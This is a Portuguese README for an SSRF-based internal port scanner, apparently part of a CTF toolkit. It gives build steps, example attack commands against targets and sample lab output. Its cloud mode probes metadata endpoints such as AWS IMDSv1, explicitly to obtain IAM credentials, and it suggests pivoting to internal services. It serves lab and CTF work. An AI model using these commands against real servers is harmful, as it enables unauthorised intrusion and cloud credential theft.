# ssrfscan — varredura de rede interna através de um SSRF

**Substitui:** `ctf-05/exploits/ssrf_portscan.py` (que disparava `curl` num
`ThreadPoolExecutor` contra o `/cors` do MagicMirror para varrer o loopback).

**Por que não é uma flag do [`portscan`](../portscan):** ali existe handshake TCP para
observar; aqui não. O único sinal é a **diferença** entre a resposta do alvo para uma
porta interna fechada e para uma aberta — corpo, status, tamanho ou tempo. Todo o valor
está no oráculo, e misturar isso com um scanner TCP só confunde os dois.

Serviço em loopback é exatamente o que o nmap externo não enxerga e o que o playbook
marca como alvo de pivô (`ctf.md` §6: "um serviço em loopback é um convite a pivotar").

## Build

```bash
cd programas/ssrfscan && go build -o ssrfscan .
```

## Marcadores

A URL (ou o corpo, com `-d`) precisa conter `PORT` e/ou `HOST`:

```
'http://alvo:8080/cors?url=http://127.0.0.1:PORT/'      # varre portas do loopback
'http://alvo/fetch?u=http://HOST:PORT/'                 # varre host E porta
```

## Modo cloud — os metadados da nuvem atrás do SSRF

Um SSRF que varre porta é recon; um que alcança o **IMDS** é credencial de IAM na
mão. `-cloud` troca a varredura de portas por um catálogo de endpoints de
metadados, passando cada um pelo marcador **URL** do template:

```bash
ssrfscan -cloud -u 'http://alvo/fetch?u=URL'
```

Cobre os endpoints **sem cabeçalho**, que são os que um SSRF de parâmetro-de-URL
consegue alcançar: AWS IMDSv1 (e a ponta IPv6 `fd00:ec2::254`), Alibaba
(`100.100.100.200`), DigitalOcean, OCI v1 e o GCP legado `v1beta1`, mais o
kubelet somente-leitura. A prova é por **marca** (todas as marcas do endpoint
têm de aparecer no corpo), então uma página de erro genérica do SSRF não vira
falso positivo.

**Limite honesto e por desenho:** o IMDSv2 da AWS (PUT + `X-aws-ec2-metadata-token`),
o GCP (`Metadata-Flavor: Google`) e o Azure (`Metadata: true`) exigem que a
requisição **interna** carregue método e/ou cabeçalho — e um SSRF de
parâmetro-de-URL não controla nem um nem outro. Para esses, o modo detecta a
**mensagem de erro** do serviço, que já prova que o IMDS está *alcançável*; extrair
o token exige um SSRF que repasse cabeçalho.

## Oráculos

| modo | quando usar |
|---|---|
| **automático** (padrão) | consulta 3 portas altas fixas (fechadas com quase certeza), guarda status+tamanho+hash do corpo **sem dígitos** e reporta o que divergir |
| `-closed "fetch failed"` | quando a mensagem de porta fechada é conhecida — foi o oráculo da ctf-05 |
| `-open "Response status"` | quando existe texto que só aparece no acerto |
| `-time` | soma o tempo ao veredito: porta aberta **não-HTTP** costuma prender a conexão até o timeout, o que nenhum oráculo de corpo pega |

Normalizar o corpo (remover dígitos) antes do hash é o que impede que o número da porta
ecoado na mensagem de erro faça **toda** porta parecer aberta.

## Uso

```bash
ssrfscan -h

# o caso da ctf-05
ssrfscan -u 'http://172.20.11.5:8080/cors?url=http://127.0.0.1:PORT/' -closed "fetch failed" -c 20

# loopback inteiro, oráculo automático, saída para logs/
ssrfscan -u 'http://alvo/proxy?url=http://127.0.0.1:PORT/' -p - -c 40 -o logs/47-ssrf-portscan-full.json

# rede docker inteira por trás do SSRF (host + porta)
ssrfscan -u 'http://alvo/fetch?u=http://HOST:PORT/' -hosts 172.18.0.0/29 \
         -p 22,80,443,3306,5432,6379,8080,9200,27017

# SSRF por POST JSON, com oráculo de tempo
ssrfscan -u http://alvo/api/import -X POST -d '{"url":"http://127.0.0.1:PORT/"}' \
         -H "Content-Type: application/json" -time
```

Achados vão para stdout (`[+] host porta evidência` + trecho da resposta) e terminam com
`# portas internas candidatas: 6379,8080` — pronto para o próximo passo (pivô, `redisprobe`).

## `-json` (NDJSON para o motor)

`-json` **acrescenta** um modo; sem a flag a saída de texto é exatamente a de sempre. Com a
flag, o stdout vira NDJSON (um evento por linha, com flush imediato) e o texto legível some
do stdout — o progresso, a baseline e o `[fim]` continuam no **stderr**. Contrato completo em
[`../EVENTOS.md`](../EVENTOS.md).

| evento | quando |
|---|---|
| `begin` | primeira linha, sempre |
| `finding` | uma por porta interna divergente, **no instante do achado** (`ftype:"ssrf-internal-port"`, `sev:"med"`, `host`, `port`, `detail` = evidência + trecho, `url` = a URL do SSRF já com `PORT`/`HOST` resolvidos) |
| `log` | `lvl:"warn"` quando a calibração não obtém baseline |
| `end` | última linha, sempre — inclusive em Ctrl+C (`ok:false`, `err:"interrompido por sinal"`) |

`end` sai com `ok:false` também quando não houve oráculo nenhum (baseline não obtida e nenhum
de `-closed`/`-open`/`-time`): nesse caso "zero achados" não é um fato, é ausência de veredito.
O `-o <arquivo>` não é afetado e continua gravando o JSON de sempre.

```bash
ssrfscan -u 'http://alvo:8080/cors?url=http://127.0.0.1:PORT/' -closed "fetch failed" -json | jq -c .
```

Saída real (laboratório em 127.0.0.1, serviço interno na 18982):

```
{"argv":["-u","http://127.0.0.1:18981/cors?url=http://127.0.0.1:PORT/","-closed","fetch failed","-p","18982,18999,1","-c","1","-json"],"kind":"begin","start":"2026-07-26T21:48:33Z","tool":"ssrfscan","v":1}
{"detail":"sem \"fetch failed\" (status 200, 106 bytes) | <html>...SERVICO INTERNO LOOPBACK OK...","ftype":"ssrf-internal-port","host":"127.0.0.1","kind":"finding","port":18982,"sev":"med","title":"porta interna 127.0.0.1:18982 responde diferente pelo SSRF","tool":"ssrfscan","url":"http://127.0.0.1:18981/cors?url=http://127.0.0.1:18982/"}
{"count":1,"dur_ms":3,"kind":"end","ok":true,"tool":"ssrfscan"}
```
